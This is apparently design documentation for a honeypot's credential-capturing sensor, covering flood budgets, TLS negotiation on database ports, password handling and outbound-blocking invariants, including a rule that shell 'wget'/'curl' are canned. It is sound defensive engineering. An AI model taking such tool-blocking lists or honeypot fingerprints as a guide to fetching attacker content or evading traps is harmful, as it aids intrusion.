- **Summary.** Past a budget the event is not written. When the window ends, each address with
  anything folded gets one event marked `event_summary: true` with the counts of connections and
  attempts, the distinct client versions and usernames (a bounded sample), the sessions and the
  first and last time ([keys](events-and-signals.md#connection-and-login-summary-keys)). It is
  written within about a second of the window's end and, for the window in progress, at shutdown
  (`crates/sensor-cred/src/main.rs#SHUTDOWN_FLUSH_TIMEOUT`, 5 s per listener). A crash loses the
  open window's counts.
- **What the budget costs.** Past the first 10 of each kind, an address's individual events and
  their timestamps are gone; the counts, the first and last time and a sample of distinct
  usernames and client versions remain. For mysql, mssql, postgresql and mongodb that means a
  flooder's usernames past the first 8 distinct per window are not recorded; for VNC nothing else
  was recorded to begin with. Passwords were never stored.
- **Bounded memory.** 1024 addresses per window, at most 64 of them from one source network, so
  one /24 or IPv6 /56 (a scanner fleet, or one host walking a /64) cannot take the table and leave
  every later source of the window invisible to scoring. A 65th address of a network joins one
  summary for that network (`source_prefix` the network, `overflow_summary: true`); once the table
  is full one more address of any network joins one `overflow` summary (`source_prefix:
  "overflow"`, `overflow_summary: true`). Each stands for many addresses and names the first of them
  as `source_ip`, so it is written as a `honeypot_connection` with `authenticated: false` and
  scoring counts it as one event with no weight and no confirmed-real latch. Filling the table now
  takes sixteen networks at their cap. Worst case per window: 2 x 1,024 first sightings, 2 x 200
  repeats and 1,041 summaries (1,024 addresses, 16 networks at the cap, 1 overflow), 3,489 lines.
- **Scoring.** An address's summary counts as the events it replaces in `event_count` and
  `established_event_count`, with one sighting of weight; the overflow and network summaries count
  one event with no weight
  ([events-and-signals.md](events-and-signals.md#connection-and-login-summary-keys)).
- **Command events (postgresql).** The query loop's `honeypot_command_exec` events go through the
  shell sensors' command-event budget (`CommandEventGate`, defaults: 12 a minute per network, burst
  200, a `command_summary` event per window; see
  [command-event budget](#command-event-budget-ssh-telnet-adb)). A session still ends at 200
  statements, so the budget is what a source spreading queries over many sessions meets. mongodb
  and the other protocols emit no command events.
- **Not configurable.** The values are constants in `source_flood.rs`; no variable turns the
  budget off.
- **Bind failures:** a protocol whose bind the OS refuses is logged and skipped; the others keep
  running, and the sensor exits 1 only when every configured protocol failed to bind
  (`crates/sensor-cred/src/main.rs#main`). The five are independent traps, and TLS adds no
  listener of its own whose loss this could hide.
- **TLS (optional):** `PROPOLIS_CRED_TLS_CERT` and `PROPOLIS_CRED_TLS_KEY` together enable TLS
  on the existing postgresql, mysql, mssql and mongodb ports. There is no TLS bind and no new
  port; vnc is unchanged. One certificate serves all four (`crates/sensor-cred/src/lib.rs#CredTls`).
  No client certificate is requested. Every handshake is bounded by the read timeout, and one that
  fails or stalls ends the session with no further event and no plaintext fallback (mssql and
  mongodb also log it at debug level). The `honeypot_connection` event is always written before
  the handshake, so a failed or abandoned handshake is still recorded.
  Plaintext clients keep working on every port. At startup the sensor logs which of the
  configured protocols TLS applies to, or a warning when none of the bound protocols can use it
  (vnc only, for example) (`crates/sensor-cred/src/main.rs#TLS_CAPABLE`).
  - **postgresql:** an SSLRequest is answered `S` and the handshake runs on the same socket; the
    StartupMessage and everything after it then travel over TLS. The reads before the upgrade are
    exact-length reads with no user-space buffer, so plaintext the client sent after the
    SSLRequest is never replayed into the TLS session: it reaches the handshake as garbage and the
    connection is dropped. This guards against an on-path party injecting plaintext behind the
    SSLRequest that a server would otherwise read as if it had arrived inside TLS. A plaintext
    StartupMessage and PasswordMessage sent after `S` get at most a TLS alert, never a PostgreSQL
    reply, and no login event
    (`crates/sensor-cred/tests/tls_integration.rs#pg_plaintext_after_s_is_dropped`). A second
    SSLRequest inside TLS closes the connection. Without the pair the answer is the unchanged `N`.
    A GSSENCRequest (code 80877104, sent first by libpq with its default `gssencmode=prefer`) is
    answered with a single `N`, with or without the pair, and the sensor keeps reading: the client
    then sends an SSLRequest (answered as above) or a plain StartupMessage
    (`crates/sensor-cred/src/postgresql.rs#handle_connection`). As in PostgreSQL's own startup
    handling, each request kind is honoured at most once per connection and none inside TLS, so
    at most two negotiation packets precede the StartupMessage; a repeated request closes the
    connection without a reply
    (`crates/sensor-cred/tests/tls_integration.rs#pg_repeated_negotiation_requests_close_the_connection`).
  - **mysql:** the greeting advertises `CLIENT_SSL` (0x0800) only when the pair is set. A 32-byte
    SSLRequest packet carrying that flag switches the session to TLS before the
    HandshakeResponse41, which then arrives over TLS and is answered OK with sequence id 3 (greeting
    0, SSLRequest 1, response 2). A client that ignores the flag is served exactly as before (OK at
    sequence id 2) (`crates/sensor-cred/src/mysql.rs#is_ssl_request`).
  - **mssql:** TLS inside TDS, per MS-TDS for TDS 7.x: the PRELOGIN response carries an ENCRYPTION
    option, the handshake records travel inside TDS PRELOGIN (0x12) packets, and once it completes
    Login7 and LOGINACK flow as raw TLS records (`crates/sensor-cred/src/tds_tls.rs`). TLS 1.3
    session tickets are switched off for mssql only, because a ticket written after the handshake
    would reach a client that has already stopped de-framing. The reply to the client's ENCRYPTION
    option (`crates/sensor-cred/src/mssql.rs#negotiate_encryption`):

    | Client offers | Reply | Session |
    |---|---|---|
    | `ENCRYPT_ON` (0x01) or `ENCRYPT_REQ` (0x03) | `ENCRYPT_ON` | TLS |
    | `ENCRYPT_OFF` (0x00) | the pre-TLS PRELOGIN response, byte for byte (VERSION only, no ENCRYPTION option) | plaintext |
    | `ENCRYPT_NOT_SUP` (0x02), or no ENCRYPTION option | `ENCRYPT_NOT_SUP` | plaintext |

    Only the low two bits of the client's value are read (`v & 0x03`); every other bit, the
    client-certificate bit 0x80 included, is ignored. This is deliberately not the MS-TDS
    server table: a real server with encryption on answers an `ENCRYPT_OFF` client with
    `ENCRYPT_REQ` and forces TLS, which would lose the Login7, and so the username, of every
    scanner that cannot do TLS. The honeypot chooses capture over fidelity, so a client offering
    `ENCRYPT_OFF` sees exactly what it saw before TLS existed. Login-only encryption (a reply of
    `ENCRYPT_OFF`) is never offered, since it would need a TLS-to-plaintext switch after Login7.
    The same capture-first rule covers a client that asked for encryption, was answered
    `ENCRYPT_ON`, and then sends a plaintext Login7 (packet type 0x10) where the first TLS
    handshake packet belongs: the first byte after PRELOGIN is read before the TDS-TLS adapter is
    built, and a 0x10 takes the plaintext Login7 path, so the username is captured in an untagged
    login event. Any other first byte goes to the adapter, which makes the same framed-or-raw
    decision it makes for a first read (`crates/sensor-cred/src/tds_tls.rs#TdsTlsAdapter`).
    Without the pair, the PRELOGIN response carries no ENCRYPTION option, as before
    (`crates/sensor-cred/src/mssql.rs#prelogin_response_without_tls_is_byte_identical_to_before`).
  - **mongodb:** on its plaintext port the sensor peeks (never consumes) the first two bytes,
    bounded by the read timeout. When they are `0x16 0x03` (a TLS handshake record and the record
    version's major byte) and the pair is set, the connection is served over TLS, the way a mongod
    in `allowTLS` mode takes both on one port. Anything else, fewer than two bytes before the
    timeout or end of stream, or no pair, takes the plaintext path. The connection event is
    written as soon as the sniff decides and before any handshake, tagged `"tls": true` when TLS
    was chosen, so a client that sends a ClientHello and then aborts, rejects the certificate, or
    stalls is recorded exactly once, as it would be on a node without TLS
    (`crates/sensor-cred/src/mongodb.rs#handle_sniffed`). A MongoDB message starts with
    its little-endian length, so a one-byte check would misroute every plaintext first message
    whose length is 22, 278, 534 and so on; with two bytes only a 790-byte first message still
    matches, and longer matching lengths exceed the 64 KiB message cap
    (`crates/sensor-cred/src/mongodb.rs#TLS_RECORD_PREFIX`). When only `0x16` has arrived the peek
    is retried every 10 ms (`crates/sensor-cred/src/mongodb.rs#SNIFF_REPEEK`). After a sniff that
    times out, the plaintext path waits up to another read timeout for the message header, so a
    silent connection can hold a slot for up to twice the read timeout, still capped by the
    maximum session duration.
  - **Event tagging:** events from a TLS session carry `"tls": true`; the key is absent, not
    false, on plaintext sessions (`crates/sensor-cred/src/lib.rs#with_tls`). For postgresql, mysql
    and mssql the `honeypot_connection` event is written before negotiation and stays untagged,
    while the login and postgresql query events of a TLS session are tagged. For mongodb the sniff
    decides TLS before the connection event is written, so every event of a TLS session is tagged,
    the connection event included, even when the handshake then fails. An mssql Login7 captured
    by the plaintext fallback above is untagged.
  - **Fail-closed:** when either variable is set (a blank value counts as unset) the pair must
    load, or the sensor exits 1 before binding any protocol; exactly one set, a non-UTF-8 value,
    an unusable pair and a key that is not mode `0600` all count. Variables are in
    [environment-variables.md](environment-variables.md); the operator view is
    [../operations/networking-tls.md](../operations/networking-tls.md#sensor-cred-in-band-tls).
  - **Validation scope:** the MSSQL TDS-TLS adapter is validated against a rustls client (TLS 1.2
    and 1.3) framed by hand in the tests and against the MS-TDS text, not against real SQL Server
    drivers. The owner smoke tests listed in
    [../operations/networking-tls.md](../operations/networking-tls.md#sensor-cred-in-band-tls)
    are still to be run.

## Cross-cutting invariants

- **Session id:** `Uuid::now_v7()` minted per accepted TCP connection by the
  listener, per datagram for catchall UDP and DNS UDP, per transfer for TFTP, and per summary
  for a DNS or TFTP `rate_limited` event or a catch-all UDP summary; carried on every event.
- **Password discipline:** every login-capturing sensor reads the password only to
  advance the protocol and drops it - never stored, logged, or placed in any event
  field (SSH `crates/sensor-ssh/src/auth.rs`, telnet `crates/sensor-telnet/src/handler.rs#handle_connection`, FTP `crates/sensor-ftp/src/handler.rs#handle_connection`, redis
  `crates/sensor-redis/src/handler.rs#Session::handle_auth`, SMTP `crates/sensor-smtp/src/handler.rs#handle_connection`, MQTT `crates/sensor-mqtt/src/handler.rs#parse_connect`, cred handlers). Tests assert absence at
  the serialized-JSON level.
- **`authenticated` flag:** `honeypot_connection` and `catchall_probe` are always
  false; ADB, TFTP and DNS events are always false (no auth step); `honeypot_login_attempt` is
  true; `honeypot_command_exec` reflects session auth state (redis false, ssh/telnet true
  post-login; http true only on a request that matched an attack signature).
- **Never-serve-outbound:** FTP RETR→550, FTP PORT/EPRT→502, ADB sync RECV→FAIL,
  SSH `direct-tcpip` refused, catchall/UDP never responds, TFTP RRQ gets one tiny
  error and never any file content, an MQTT PUBLISH is recorded but never delivered,
  retained or forwarded, a DNS query gets REFUSED and no record, shell `wget`/`curl`
  canned - no sensor fetches or serves attacker-directed content.

## Notes

- `SensorConfig` in `sensor-framework/src/config.rs` is the framework's aggregate
  config type but is **not** used by the individual sensor binaries; each sensor
  defines its own `Config` struct. It appears to be dead or reference-only surface
  `[inferred]`.
- The SSH version-exchange wire string (`SSH-2.0-<banner>`) is `[inferred]` from
  the banner default and handshake usage; the exact formatting function body was
  not read line-by-line.
